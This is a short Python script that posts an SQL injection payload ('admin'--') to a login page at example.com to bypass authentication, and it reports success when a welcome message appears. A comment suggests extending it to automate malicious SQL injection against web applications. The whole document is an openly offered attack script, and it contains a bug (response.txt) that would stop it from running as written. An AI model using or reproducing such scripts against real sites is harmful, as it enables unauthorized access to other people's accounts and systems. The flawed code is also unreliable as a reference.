import requests

target_url = "http://example.com/vulnarable-page"
payload = {"username":"admin'--","password":"irelevant"}

response = requests.post(target_url,data = payload)
if "welcome back,admin" in response.txt:
    print("SQL injection Successful: Managed to bypass authentication")


# this could be engineered to automate the process of injecting malicous sql queries into webapplication input
